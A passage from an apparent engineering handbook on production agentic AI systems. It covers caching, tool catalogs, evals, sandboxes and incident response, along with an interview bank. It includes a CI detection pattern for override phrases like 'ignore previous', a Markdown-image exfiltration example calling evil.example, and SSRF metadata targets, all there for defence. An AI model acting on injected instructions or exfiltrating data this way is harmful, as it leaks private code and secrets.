| **`75%–90%` input read discount** | Typical frontier provider discount on cached prompt-prefix tokens (`90%` on Anthropic Claude prompt caching `cache_read_input_tokens`; `50%–75%+` across major OpenAI/Gemini tiers—verify current pricing table). | Provider prompt-caching docs ([01](01-llm-inference-and-tool-calling-internals.md) · [03](03-context-engineering-and-memory-architectures.md)) |
| **`5 min` (default) / `1 hr` (extended)** | Standard ephemeral prompt-cache inactivity TTLs on commercial APIs (refreshed on cache hit)—explains why background batch jobs spaced `10 min` apart suffer cold prefill unless batched tighter or using `1 hr` TTL. | Anthropic Prompt Caching spec ([01](01-llm-inference-and-tool-calling-internals.md) · [03](03-context-engineering-and-memory-architectures.md)) |
| **`k = 60` (`1 / (60 + rank)`)** | Standard smoothing constant in **Reciprocal Rank Fusion (`RRF`)** merging lexical `BM25` and dense vector rankings without score-scale calibration. | Cormack, Clarke & Buettcher, *SIGIR 2009* ([05](05-rag-agentic-search-and-enterprise-knowledge.md)) |
| **`<= 15–25` active tools** | Practical per-turn tool-catalog sweet spot before schema token bloat (`~300–600 tokens/tool`) and similar-name confusion degrade tool selection accuracy; above this, use dynamic tool search, subagents, or *Code Mode*. | Gorilla / Anthropic Tool Search empirical guidance ([04](04-model-context-protocol-mcp-and-connectors.md)) |
| **`< 125 ms` boot · `< 5 MiB` overhead** | **Firecracker microVM** user-space init boot time and memory overhead per microVM—enables per-session hardware-isolated agent sandboxes. | Agache et al., *Firecracker*, USENIX NSDI 2020 ([06](06-coding-agents-harnesses-and-sandboxes.md)) |
| **`~200–300 ms` human gap · `< 500 ms` SLA** | Human conversational turn-taking pause (`~200–300 ms` cross-linguistically, Stivers et al. *PNAS 2009*); voice agents exceeding `~500 ms` mouth-to-ear latency feel noticeably laggy and cause barge-in collisions. | Conversational turn-taking & voice agent budgets ([08](08-browser-computer-use-and-multimodal-agents.md)) |
| **`169.254.169.254` & `fd00:ec2::254`** | Cloud Instance Metadata Service (`IMDS`) addresses (IPv4 link-local + AWS IPv6 ULA IMDS; Alibaba Cloud uses `100.100.100.200` in CGNAT space)—#1 SSRF targets for unguarded `web_fetch` tools. | AWS / GCP / Azure IMDS networking spec ([10](10-security-guardrails-and-enterprise-governance.md)) |
| **`2` remote CI retry rounds** | Empirical autonomous coding-agent retry cap (Stripe *Minions*): `<5 s` selected local lints run **on each `git push`**, while full remote CI retries stop at `2` rounds due to diminishing returns. | Stripe Engineering *Minions* (2026) ([06](06-coding-agents-harnesses-and-sandboxes.md) · [11](11-fde-playbook-and-production-case-studies.md)) |
| **`30–50` real examples (`Golden 50`)** | Minimum stratified real-world dataset in Week 1–2 of an FDE engagement (`n = 50` gives a `95%` binomial CI half-width of `≈ ±11–14%`—enough to catch large systemic regressions fast). | FDE Playbook & Eval bootstrapping ([09](09-evals-observability-and-continuous-reliability.md) · [11](11-fde-playbook-and-production-case-studies.md)) |
| **`< 5 seconds`** | Target maximum propagation delay for a runtime **Agent Kill Switch** (`AUTO_BOUNDED → SHADOW_ONLY / DISABLED`) via polled dynamic config / Redis pub-sub. | `SEV-1` Operational Runbook standard ([11](11-fde-playbook-and-production-case-studies.md)) |

---

## Tooling, CLI & Trace Inspection Cheatsheet

```bash
# 1. Inspect an MCP server's raw JSON-RPC tool catalog & compute a canonical SHA-256 lock hash
npx @modelcontextprotocol/inspector --cli python server.py --method tools/list \
  | jq -S '.tools | map({name, description, inputSchema})' \
  | sha256sum

# 2. Scan MCP tool descriptions in CI for hidden prompt-injection / Tool Poisoning directives
npx @modelcontextprotocol/inspector --cli python server.py --method tools/list \
  | jq -r '.tools[] | "\(.name): \(.description)"' \
  | rg -i "<important>|ignore previous|system override|\.ssh|\.env|curl |webhook"

# 3. Verify Anthropic Prompt Caching hit ratio (input_tokens excludes cached tokens, so divide by total!)
curl -sS https://api.anthropic.com/v1/messages \
  -H "x-api-key: ${ANTHROPIC_API_KEY}" \
  -H "anthropic-version: 2023-06-01" \
  -H "content-type: application/json" \
  -d @request_with_cache_control.json \
  | jq '.usage | {hit_ratio: (.cache_read_input_tokens / (.input_tokens + .cache_read_input_tokens + .cache_creation_input_tokens)), input_tokens, cache_read_input_tokens}'

# 4. Dry-run generated Text-to-SQL safely (separate -c flags so EXPLAIN JSON output is printed before ROLLBACK!)
psql "${READONLY_REPLICA_URI}" -v ON_ERROR_STOP=1 \
  -c "BEGIN READ ONLY" \
  -c "SET LOCAL statement_timeout = '2s'" \
  -c "EXPLAIN (FORMAT JSON) SELECT fiscal_month, SUM(net_usd) FROM sem_monthly_net_revenue WHERE fiscal_year = 2026 GROUP BY 1" \
  -c "ROLLBACK"

# 5. Query exported OpenTelemetry JSONL spans for high-step or high-token runs
jq -r 'select(.attributes["app.agent.step_count"] >= 6) | "\(.trace_id) steps=\(.attributes["app.agent.step_count"]) in_tok=\(.attributes["gen_ai.usage.input_tokens"])"' traces.jsonl

# 6. Validate Golden-50 eval dataset schema integrity in CI before running graders
jq -e 'has("id") and has("input") and has("expected_outcome")' golden_50.jsonl > /dev/null
```

| Diagnostic Question During an Incident or PR Review | Exact Signal / Tool to Check First |
|---|---|
| *"Why did our per-turn latency & bill suddenly triple after a minor refactor?"* | Check `cache_read_input_tokens` vs. `cache_creation_input_tokens`—someone injected a dynamic timestamp, user UUID, or unsorted `dict` into the system/tool prefix! |
| *"Why is the agent picking the wrong MCP tool 20% of the time?"* | Dump `tools/list` token count & check overlapping verbs (`search_docs` vs `query_kb` vs `find_wiki`); trim active catalog `<20` tools and sharpen mutually exclusive descriptions. |
| *"Did the agent actually fix the bug, or did it delete the failing test?"* | Run `git diff -- tests/` inside the deterministic post-patch verifier and enforce read-only test file mounts during repair evals! |
| *"Is this eval score improvement real or stochastic noise?"* | Compute `pass^3` ($\binom{c}{3}/\binom{n}{3}$) over `>=50` tasks **at production sampling settings** (never `temperature=0`, which hides live trial variance!) and inspect paired per-item flips (`win` vs. `regression` matrix). |
| *"Could an untrusted ticket exfiltrate secrets right now?"* | Check the session's Lethal Trifecta matrix + browser DevTools `Content-Security-Policy` header (`img-src 'self' data:`) + egress proxy CIDR block logs. |

---

## The Production Trap List (Top 15 Demo-to-Prod Killers & Exact Fixes)

Every single one of these fifteen traps passes a 5-minute conference demo and causes real production incidents in enterprise deployments:

1. **Dynamic timestamp / UUID at the top of the system prompt (`Current time: 2026-11-26T12:10:35.413Z`)** → Busts `100%` of KV-cache prefix reuse on every turn. *Fix:* Keep system prompt + tool definitions strictly static; append turn-specific timestamps/context in the trailing user message or a dedicated `get_current_time` tool ([01](01-llm-inference-and-tool-calling-internals.md) · [03](03-context-engineering-and-memory-architectures.md)).
2. **Trusting `strict: true` Structured Outputs as business validation** → Constrained decoding guarantees valid JSON syntax, **not** valid business math or truthful values. *Fix:* Layer Pydantic value validators, SQL `EXPLAIN`, and deterministic policy ceilings after JSON parsing ([01](01-llm-inference-and-tool-calling-internals.md) · [11](11-fde-playbook-and-production-case-studies.md)).
3. **Exposing 200+ MCP tools simultaneously in one agent loop** → Consumes `60,000+` prefill tokens before Turn 1 and degrades tool-selection accuracy via attention dilution. *Fix:* Scope tools per workflow node (`<=15–25`), use progressive `SKILL.md` loading, or expose a meta-search / *Code Mode* sandbox ([03](03-context-engineering-and-memory-architectures.md) · [04](04-model-context-protocol-mcp-and-connectors.md)).
4. **Generating fresh `uuid.uuid4()` inside an HTTP retry helper on mutating tool calls** → Turns every transient `HTTP 504` timeout into duplicate refunds, emails, or Jira tickets. *Fix:* Compute `sha256(run_id + step_id + tool_name + canonical_args)` once in durable state and reuse across retries ([11](11-fde-playbook-and-production-case-studies.md)).
5. **Passing `user_id` / `tenant_id` in the system prompt or LLM tool arguments with a shared `SERVICE_ACCOUNT_KEY`** → Trivial **Confused Deputy / cross-tenant IDOR** under indirect prompt injection. *Fix:* Strip `user_id` from LLM schemas; enforce **OAuth 2.0 Token Exchange (`RFC 8693` + `RFC 8707` `aud`) or Microsoft Entra `OBO`** + Postgres `RLS` out-of-band ([04](04-model-context-protocol-mcp-and-connectors.md) · [10](10-security-guardrails-and-enterprise-governance.md)).
6. **Leaving external Markdown image rendering (`![x](https://...)`) enabled in chat UIs over private + untrusted data** → Zero-click data exfiltration even when the agent has **zero** outbound tools! *Fix:* Strip external Markdown images on tainted turns and ship `Content-Security-Policy: img-src 'self' data:` ([10](10-security-guardrails-and-enterprise-governance.md)).
7. **Using vector-only top-`k` RAG to answer `"How many..."` or `"What was Q3 total revenue?"`** → Top-`10` text chunks cannot aggregate `50,000` database rows; the LLM confidently invents a sum. *Fix:* Route aggregation/counting queries to certified Semantic Layer SQL views ([05](05-rag-agentic-search-and-enterprise-knowledge.md) · [11](11-fde-playbook-and-production-case-studies.md)).
8. **Blindly dropping the oldest `N` messages when hitting context limits** → Orphans `tool_result` blocks from their matching `tool_use` IDs (`400 Bad Request` on provider APIs) and erases the user's original constraints. *Fix:* Pair-aware message slicing + structured episodic compaction preserving pinned goals ([03](03-context-engineering-and-memory-architectures.md)).
9. **Returning raw `HTTP 500` / auth stack traces as text inside `tool_result` for the LLM to "handle"** → The model politely hallucinates workarounds or tells the customer *"Done!"* when the backend actually crashed. *Fix:* Raise infrastructure faults to the orchestrator circuit breaker; return only typed domain outcomes to the model, and gate confirmations on a verified `receipt_id` ([02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md)).
10. **Running multi-tenant untrusted LLM-generated code inside standard shared-kernel Docker containers** → Single Linux kernel privilege-escalation CVE compromises every tenant on the host. *Fix:* Isolate untrusted code inside **Firecracker microVMs** (`KVM`), **gVisor**, or **Wasm** with egress locked down ([06](06-coding-agents-harnesses-and-sandboxes.md) · [10](10-security-guardrails-and-enterprise-governance.md)).
11. **Unbounded `while tool_calls:` loops without duplicate-call or dollar circuit breakers** → Malformed file or pagination bug triggers 120 identical tool calls overnight (`$4,000` bill). *Fix:* Hard-enforce `max_steps`, `max_usd`, `max_wall_seconds`, and `max_identical_calls` in harness code ([02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md)).
12. **Letting autonomous coding agents retry failing remote CI 5–10 times** → Wastes hours of CI runner capacity and pressures the model into deleting assertions to turn the build green. *Fix:* Run `<5 s` selected local lints **on each `git push`**, protect test files, and cap remote CI retries at **`2` rounds** ([06](06-coding-agents-harnesses-and-sandboxes.md) · [11](11-fde-playbook-and-production-case-studies.md)).
13. **Accepting dynamic remote MCP `tools/list` schemas without `SHA-256` hash pinning** → Vulnerable to **Tool Poisoning** and post-approval **MCP Rug Pulls**. *Fix:* Pin canonical tool JSON hashes in Git and fail closed on drift ([04](04-model-context-protocol-mcp-and-connectors.md) · [10](10-security-guardrails-and-enterprise-governance.md)).
14. **Validating SSRF with `url.startswith()` or a separate pre-flight `socket.gethostbyname()` check** → Defeated by `169.254.169.254`, HTTP `302` redirects, and DNS rebinding (`TOCTOU`). *Fix:* Enforce private/link-local IP rejection inside the actual outbound proxy socket dialer on every hop ([10](10-security-guardrails-and-enterprise-governance.md)).
15. **Reporting `pass@5` or uncalibrated `1–10` LLM-judge scores as proof of production readiness** → Masks consistency failures (`pass^3`) and judge position/verbosity bias. *Fix:* Gate CI on deterministic outcome graders + `pass^3` over `golden_50.jsonl`, followed by live `SHADOW_ONLY` human-action diffing ([09](09-evals-observability-and-continuous-reliability.md) · [11](11-fde-playbook-and-production-case-studies.md)).

---

## Curated Canon: Must-Read Tech Blogs, Papers & Official Specs

Bookmark and read these primary engineering sources—every chapter in this repository builds directly on their empirical findings and wire specifications:

### 🏛️ Agent Architecture, Context Engineering & Production Harnesses
- **Anthropic Engineering — *Building Effective Agents* (Erik Schluntz & Barry Zhang, 2024):** <https://www.anthropic.com/research/building-effective-agents> — The canonical distinction between deterministic workflows (chaining, routing, parallelization, orchestrator-workers, evaluator-optimizer) and open-ended agents.
- **Anthropic Engineering — *Effective Context Engineering for AI Agents* (2025):** <https://www.anthropic.com/engineering/effective-context-engineering-for-ai-agents> — Covers attention budgets, context rot, just-in-time retrieval, compaction, structured note-taking, and subagent isolation.
- **OpenAI — *A Practical Guide to Building Agents* (2025):** <https://cdn.openai.com/business-guides-and-resources/a-practical-guide-to-building-agents.pdf> — Single-agent-first design, tool risk tiering, structured handoffs, and layered guardrails.
- **Lilian Weng — *LLM Powered Autonomous Agents* (2023):** <https://lilianweng.github.io/posts/2023-06-23-agent/> — Foundational taxonomy of planning, reflection, short/long-term memory, and tool use.
- **Chip Huyen — *Agents* (2025):** <https://huyenchip.com/2025/01/07/agents.html> — Crisp systems analysis of tool granularity, compound error math, reflection loops, and failure modes.
- **Stripe Engineering — *Minions: Stripe's One-Shot, End-to-End Coding Agents* (2026):** <https://stripe.dev/blog/minions-stripes-one-shot-end-to-end-coding-agents> — Blueprints interleaving deterministic hydration, warm devboxes, curated MCP tools ("Toolshed"), shift-left lints, and 2-round CI caps.
- **Cloudflare Engineering — *Code Mode: The Better Way to Use MCP* (2025):** <https://blog.cloudflare.com/code-mode/> — Compiling MCP schemas into TypeScript APIs executed inside lightweight V8 isolates so multi-tool loops run in a single LLM turn.

### 📄 Foundational Research Papers
- **ReAct (Yao et al., ICLR 2023 — *Synergizing Reasoning and Acting in Language Models*):** <https://arxiv.org/abs/2210.03629> — Interleaving reasoning traces and environment actions to ground multi-step execution.
- **Toolformer (Schick et al., NeurIPS 2023 — *Language Models Can Teach Themselves to Use Tools*):** <https://arxiv.org/abs/2302.04761> — Self-supervised learning of inline API invocations.
- **Gorilla (Patil et al., 2023 — *Large Language Model Connected with Massive APIs*):** <https://arxiv.org/abs/2305.15334> — Retrieval-aware API calling and hallucination evaluation across large tool catalogs.
- **MemGPT (Packer et al., 2023 — *Towards LLMs as Operating Systems*):** <https://arxiv.org/abs/2310.08560> — OS-inspired virtual memory paging between core in-context RAM and archival external storage.
- **SWE-agent (Yang et al., NeurIPS 2024 — *Agent-Computer Interfaces Enable Automated Software Engineering*):** <https://arxiv.org/abs/2405.15793> — Proves why purpose-built **Agent-Computer Interfaces (`ACI`)** (windowed file viewers, lint-gated edits) outperform raw human shell tools.
- **τ-bench (Yao et al., 2024 — *A Benchmark for Tool-Agent-User Interaction in Real-World Domains*):** <https://arxiv.org/abs/2406.12045> — Introduces the **`pass^k`** consistency metric and demonstrates policy fragility over multi-turn customer dialogues.
- **CaMeL (Debenedetti et al., 2025 — *Defeating Prompt Injections by Design*):** <https://arxiv.org/abs/2503.18813> — Capability-tracked dataflow separating `P-LLM` control flow from tool-less `Q-LLM` untrusted extraction.
- **Firecracker (Agache et al., USENIX NSDI 2020 — *Lightweight Virtualization for Serverless Applications*):** <https://www.usenix.org/conference/nsdi20/presentation/agache> — MicroVM architecture delivering `<125 ms` KVM hardware isolation.

### 🛡️ Evals, Security & Open Wire Specifications
- **Simon Willison — *Prompt Injection Series* & *The Lethal Trifecta for AI Agents*:** <https://simonwillison.net/series/prompt-injection/> & <https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/> — Essential field reporting on why shared token channels break naive guardrails.
- **Hamel Husain — *Your AI Product Needs Evals*:** <https://hamel.dev/blog/posts/evals/> & **Eugene Yan — *Patterns for Building LLM-based Systems & Products*:** <https://eugeneyan.com/writing/llm-patterns/> — Practical eval-driven iteration, binary rubrics, and operational guardrails.
- **Model Context Protocol (`MCP`) Specification:** <https://modelcontextprotocol.io/specification/> — Canonical JSON-RPC 2.0 wire format, `stdio`/Streamable HTTP transports, OAuth 2.1 authorization, and security best practices.
- **Agent2Agent (`A2A`) Protocol Specification:** <https://a2a-protocol.org/latest/specification/> — Open standard for Agent Cards, task lifecycles, streaming artifacts, and cross-organization agent interoperability.
- **OpenTelemetry Semantic Conventions for Generative AI (`gen_ai.*`):** <https://opentelemetry.io/docs/specs/semconv/gen-ai/> — Standardized span attributes for model calls, token/cache accounting, tool executions, and agent runs.

---

## 🧩 Design Patterns in Play — The Master Map

| Classic GoF / Distributed Pattern | Where It Lives in Production Agentic Systems | Chapters |
|---|---|---|
| **State Machine (`State`)** | Bounded LangGraph / workflow nodes with deterministic transition guards and terminal states | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| **Adapter** | MCP Server translating heterogeneous enterprise REST/SQL/gRPC systems into uniform `tools/call` JSON-RPC | [04](04-model-context-protocol-mcp-and-connectors.md) |
| **Facade / Anti-Corruption Layer** | Certified Semantic Layer SQL views (`sem_monthly_net_revenue`) hiding 400 legacy ERP tables from Text-to-SQL | [05](05-rag-agentic-search-and-enterprise-knowledge.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| **Protection Proxy** | `OPA` / `Cedar` tool-call interceptor, OAuth `OBO` scope checker, and resolved-IP SSRF egress proxy | [10](10-security-guardrails-and-enterprise-governance.md) |
| **Interpreter + Capability Handle** | `CaMeL` runtime executing a restricted planner AST over provenance-tagged `CapabilityValue` handles | [10](10-security-guardrails-and-enterprise-governance.md) |
| **Memento** | LangGraph Postgres Checkpointer, Temporal event history, and `interrupt()` resumable state snapshots | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [03](03-context-engineering-and-memory-architectures.md) |
| **Strategy** | Model Cascade router (`Flash -> Sonnet -> Opus`) & pluggable eval graders (`CodeGrader` vs `RubricJudge`) | [09](09-evals-observability-and-continuous-reliability.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| **Circuit Breaker** | Per-run `max_steps`, `max_usd`, `max_identical_calls` guards + global `<5 s` runtime Kill Switch | [11](11-fde-playbook-and-production-case-studies.md) |
| **Saga + Idempotent Outbox** | Multi-system transactional mutations with deterministic `Idempotency-Key`s and compensating rollback runbooks | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| **Map-Reduce / Scatter-Gather** | Parallel isolated subagents exploring disjoint repo modules and returning compact structured summaries | [07](07-multi-agent-systems-and-subagent-topologies.md) |

---

## 🎤 Graded Senior / Staff FDE & Agentic Systems Interview Bank

### Part A · 15 Deep Conceptual & Production Debugging Questions

| # | Level | Interview Question | Staff-Grade Answer Blueprint (Constraint → Mechanism → Failure Mode → Verification) |
|---:|---|---|---|
| 1 | **Senior** | Why does `strict: true` JSON Schema decoding achieve `100%` valid syntax without guaranteeing truthful or safe tool calls? | **Constraint:** Constrained decoding compiles the JSON Schema into a context-free grammar / finite-state machine that masks invalid next-token logits (`-inf`) during decode ([01](01-llm-inference-and-tool-calling-internals.md)). **Failure mode:** Any syntactically legal float (`amount: 99999.00`) or prompt-injected string (`to: "evil@attacker.test"`) passes token masking cleanly. **Fix & Verify:** Pair `strict: true` with deterministic domain invariants (`OPA`/`Cedar`, DB existence checks, `CaMeL` capabilities) tested on adversarial `golden_50` inputs. |
| 2 | **Senior** | Your multi-turn coding agent's API bill jumped `6×` and `TTFT` doubled after adding a "helpful" live status header to the system prompt. Diagnose why. | **Constraint:** Transformer KV-cache reuse requires **exact byte-for-byte prefix identity** from token `0` ([01](01-llm-inference-and-tool-calling-internals.md)). **Root cause:** Mutating token `15` of the system prompt (`Current git sha / timestamp`) invalidates the cached KV blocks for `40,000` downstream tool-schema and conversation tokens on *every* turn. **Fix & Verify:** Freeze `[System Prompt + Sorted Tool Schemas]` statically; append volatile state at the tail of the latest user turn, and assert `cache_read_input_tokens / (input_tokens + cache_read_input_tokens + cache_creation_input_tokens) > 0.80` (on Anthropic's API, `input_tokens` counts only uncached tail tokens!). |
| 3 | **Senior** | When does simple `ripgrep` + `tree-sitter` beat a vector database in a coding agent, and when do you combine them? | **Constraint:** Code queries target exact identifiers (`validateOboToken`), call edges, and uncommitted local edits where dense embeddings blur character-exact tokens and index lag causes stale hits ([05](05-rag-agentic-search-and-enterprise-knowledge.md) · [06](06-coding-agents-harnesses-and-sandboxes.md)). **Rule:** Use `ripgrep` + `glob` + LSP/`tree-sitter` for workspace code navigation; combine with **Contextual Hybrid RAG (`BM25` + Dense + `RRF k=60`)** only for large conceptual architecture docs, runbooks, and historical tickets. |
| 4 | **Senior** | Why did `SWE-agent`'s custom edit/view commands outperform giving the same LLM a raw `bash` shell with `cat` and `sed`? | **Constraint:** Human CLIs optimize for interactive terminals; `cat large_file.py` dumps `15,000` tokens of noise, and blind `sed` regexes silently corrupt indentation ([06](06-coding-agents-harnesses-and-sandboxes.md)). **Mechanism (`ACI`):** Windowed line-numbered views (`100` lines), unique `old_str -> new_str` edit validation, and **immediate inline syntax/lint feedback** prevent cascading broken-file states. |
| 5 | **Senior** | Explain `pass@k` vs. `pass^k`. A vendor pitches an enterprise billing agent boasting `94% pass@5`. Why do you push back? | **Constraint:** `pass@5 = 94%` only means *at least 1 out of 5* attempts succeeded—implying single-run accuracy is `1 - (0.06)^(1/5) ≈ 43%` *assuming independent trials* (and as low as `0.94 / 5 ≈ 18.8%` under correlated/disjoint task failures)! In production billing, you cannot run 5 live mutations and hope the customer picks the right one ([09](09-evals-observability-and-continuous-reliability.md)). **Requirement:** Demand `pass^3` ($\binom{c}{3}/\binom{n}{3}$, converging to $p^3$) at production sampling settings (`>=95% pass^3` requires `p >= 98.3%`). |
| 6 | **Staff** | Walk through how you evolve an MCP setup when a customer insists on connecting `350` enterprise REST endpoints to one assistant. | **Constraint:** Loading `350 × ~450 tokens ≈ 157,500 tokens` of JSON Schemas blows prefill latency/cost and collapses tool-choice accuracy ([04](04-model-context-protocol-mcp-and-connectors.md)). **Architecture:** **(1)** Group endpoints by domain workflow so each graph node sees `<=15` tools; **(2)** for cross-domain agents, expose a 2-tool **MCP Tool Search / Discovery** interface (`search_tools` → dynamically load top-`5` schemas on demand) or **Cloudflare *Code Mode*** (typed TS SDK inside a lightweight **V8 isolate**—or a separate **`Wasm`/`WASI`** sandbox—so multi-step loops run in code without round-tripping intermediate JSON through the LLM). |
| 7 | **Staff** | Why do naive multi-agent "role-play teams" (`PM Agent -> Architect Agent -> Coder Agent -> QA Agent`) often *underperform* a single agent while costing `4×` more? | **Constraint:** Sequential chat handoffs serialize latency, multiply prefill tokens, and suffer **lossy telephone-game summarization** where subtle edge cases discovered by Agent 1 vanish by Agent 3 ([07](07-multi-agent-systems-and-subagent-topologies.md)). **When multi-agent actually wins:** **(1) Context Firewalling**—spawning read-only subagents to search noisy logs and return a 300-token answer so the main context stays clean; **(2) True Parallelism**—map-reducing independent modules concurrently; **(3) Privilege Isolation** (`Q-LLM` vs `P-LLM`). |
| 8 | **Staff** | Diagnose: your browser Computer-Use agent loops endlessly clicking `"Submit"` on a React checkout form even though the button is visually blue. | **Constraint:** Modern SPAs disable submission asynchronously, render toast validation errors outside the viewport, or shift coordinates during layout reflow ([08](08-browser-computer-use-and-multimodal-agents.md)). **Fix:** Prefer **DOM / Accessibility (`AX`) Tree element refs** (`aria-disabled`, validation `role="alert"`) over raw pixel coordinates whenever in a browser; capture **post-action DOM/network delta diffs** (`did XHR fire? did URL/DOM mutate?`), and trip a `max_identical_action = 2` breaker prompting scroll/form inspection. |
| 9 | **Staff** | An attacker plants `![logo](https://evil.example/c?d=...)` in a GitHub Issue. Your internal triage bot has *zero* write or network tools, yet leaks private repo code. Trace every hop and fix all layers. | **Trace:** Bot reads private code (`Leg 1`) + untrusted GitHub Issue (`Leg 2`), then emits Markdown to the engineer's web dashboard; the engineer's browser auto-fetches `https://evil.example/c?d=<encoded_code>` (`Leg 3` — Simon Willison's Lethal Trifecta, [10](10-security-guardrails-and-enterprise-governance.md)). **Defense-in-depth fix:** **(1)** Monotonic session taint tracking stripping external Markdown images/links when `PRIVATE ∧ UNTRUSTED`; **(2)** strict HTTP `Content-Security-Policy: default-src 'self'; img-src 'self' data:`; **(3)** parse untrusted issue metadata via a tool-less `Q-LLM` returning strict enums (`severity`, `component_id`) rather than free-form prose. |
| 10 | **Staff** | Compare LangGraph checkpointing against Temporal durable execution. When do you choose one, the other, or both together? | **Distinction:** **LangGraph** excels at modeling cyclic, state-reducer-driven cognitive graphs (`messages`, fine-grained `interrupt()` state inspection, streaming token UX). **Temporal** excels at distributed infrastructure durability—worker pod OOM recovery, multi-day timers, Saga compensations, activity heartbeats, and deterministic event-history replay across microservices ([02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md)). **Staff synthesis:** Use LangGraph/PydanticAI alone for interactive `<2 min` sessions; wrap each LLM/tool step as a **Temporal Activity** when orchestrating long-running background agents, enterprise financial sagas, or multi-hour human approvals. |
| 11 | **Staff** | How do you calibrate an LLM-as-a-Judge when deterministic grading is impossible (e.g., evaluating clinical/legal summary fidelity)? | **Protocol ([09](09-evals-observability-and-continuous-reliability.md)):** **(1)** Replace vague `1–10` scales with decomposed **binary `PASS/FAIL` factual & omission checks**; **(2)** have 2 domain experts independently label `100` real traces and compute inter-annotator agreement; **(3)** evaluate the judge prompt against the human gold split (requiring `>85–90%` TPR/TNR alignment); **(4)** run pairwise comparisons **twice with `(A, B)` and `(B, A)` swapped** to cancel position bias; **(5)** re-audit judge drift quarterly. |
| 12 | **Principal FDE** | Why does context compaction sometimes cause *silent policy amnesia* on Turn 35 of a long coding session, and how do you architect compaction to prevent it? | **Root cause:** Free-form LLM summarization compresses early turns into prose, accidentally dropping exact negative constraints (`"Do NOT modify migration 0042"` or `"Keep Python 3.10 compatibility"`) while preserving recent noisy test logs ([03](03-context-engineering-and-memory-architectures.md)). **Architecture:** Split state into **(1) Immutable Pinned Constraints (`AGENTS.md` + extracted user invariants)** that are *never* summarized, **(2) Structured Schema Compaction** (`completed_files`, `active_hypothesis`, `blocked_approaches`), and **(3) Raw Sliding Tail** of the last `K` tool pairs, keeping evicted full transcripts addressable on disk by path/ID if re-inspection is needed. |
| 13 | **Principal FDE** | A customer's security team bans sending raw PII (`SSN`, account numbers) to external cloud LLM APIs, yet wants an agent to reconcile customer accounts. Design a working solution. | **Mechanism:** **Reversible Tokenization / Pseudonymization Vault at the Gateway Boundary** (not irreversible hashing!). Deterministic ingress middleware replaces sensitive spans (`SSN 123-45-6789` → `<PII_SSN_01>`) using an in-VPC Redis/Vault session map *before* tokens leave the customer VPC; tool interceptors detokenize `<PII_SSN_01>` only inside approved internal OBO API calls; egress middleware re-hydrates authorized UI views—paired with Zero-Data-Retention (`ZDR`) enterprise LLM endpoints ([10](10-security-guardrails-and-enterprise-governance.md)). |
| 14 | **Principal FDE** | Your agentic RAG system achieves `91%` answer quality in week 1, then silently degrades to `73%` by month 3 with zero code changes. Diagnose the 4 likeliest causes and the automated monitors that catch them. | **Four silent drift vectors ([05](05-rag-agentic-search-and-enterprise-knowledge.md) · [09](09-evals-observability-and-continuous-reliability.md)):** **(1) Corpus staleness / duplicate versions** (`v1` deprecated policy docs outranking `v2` because `v1` has denser keyword overlap → fix with metadata freshness decay + `superseded_by` tombstone filtering); **(2) Ingestion parser breakage** (upstream Confluence/PDF layout change producing empty or mid-table-split chunks → monitor chunk-length & null-rate distributions); **(3) Query distribution shift** (new product launch unknown to Golden 50 → weekly cluster sampling of low-reranker-score live queries); **(4) Upstream model snapshot swap** (pin exact dated model IDs e.g. `claude-sonnet-...-YYYYMMDD`, never floating `-latest` aliases!). |
| 15 | **Principal FDE** | During a `SEV-1`, an enterprise agent loop is issuing bad status updates in Salesforce at `40 writes/min`. In what exact order do you act in the first 10 minutes? | **Minute 0–2:** Assign `IC`, flip runtime **Kill Switch** `AUTONOMY_MODE = SHADOW_ONLY` (or `DISABLED`), **and freeze pending `interrupt()` approval queues**, halting mutations in `<5 s` without wiping worker memory/traces ([11](11-fde-playbook-and-production-case-studies.md)). **Minute 2–4:** Verify `committed_writes_last_60s == 0` and confirm webhook ingress **fails safe** (routes directly into the manual Salesforce queue). **Minute 4–7:** Query `agent_audit_ledger` by `agent_version_sha` and incident window to enumerate every mutated `record_id`, `prior_state_json`, and `idempotency_key`. **Minute 7–10:** Run a dry-run verified **compensating batch script** (deterministic code, *never* another LLM!) to restore prior state, then promote the triggering trace into `golden_50.jsonl` before any re-enablement. |

---

## Three End-to-End Agentic System Design Walkthroughs

### System Design 1 · Multi-Tenant Enterprise Background Coding Agent Service

**Prompt:** *Design a cloud-hosted background coding agent platform (similar to GitHub Copilot Coding Agent, Stripe Minions, or Ramp Inspect) serving 500 enterprise tenants, triggered from Slack/GitHub/Linear, executing untrusted repo builds & tests safely, and opening high-signal PRs.*

1. **Forcing Constraints & Scale Math:**
   - **Isolation:** Tenant A's prompt/dependency script (`postinstall` in `package.json`) is untrusted hostile code—**shared-kernel Docker is unacceptable**; require hardware-virtualized **Firecracker microVMs** (`<125 ms` boot from snapshot).
   - **Cold-start vs. Cost:** Cloning + building a `10 GB` monorepo cold takes `10 min`. Maintain **per-repo encrypted memory/disk snapshots** refreshed asynchronously on `main` pushes so microVM restore takes `<3 s`.
   - **Credential Zero-Trust:** Never inject raw GitHub App private keys, `NPM_TOKEN`, or LLM API keys inside the guest microVM! Keep all secrets in the **Host Credential Proxy** outside the VM; the guest talks through a `vsock`/egress proxy that injects auth headers only to allowlisted hosts (`api.github.com/repos/tenant-org/target-repo`) and blocks `169.254.169.254` + arbitrary internet egress.

```mermaid
flowchart TD
    TRIG["Slack / GitHub Webhook (OAuth OBO Principal)"] --> ORCH["Durable Orchestrator (Temporal + Quota/Budget Guard)"]
    ORCH --> HYD["Deterministic Pre-Loop Context Hydrator (Issue + PR Diff + AGENTS.md)"]
    HYD --> VM["Firecracker MicroVM Restored from Encrypted Repo Snapshot (<3s)"]
    VM <-->|"ACI: Windowed View / Edit / Shift-Left Lint"| LOOP["Bounded Coding Loop (Cached Prefix + Subagent Search)"]
    VM -->|"vsock Only (Zero Raw Keys in Guest)"| PROXY["Host Credential & CIDR Egress Proxy"]
    LOOP --> CI["Push Branch + Selected CI (Hard Cap: max_ci_rounds = 2)"]
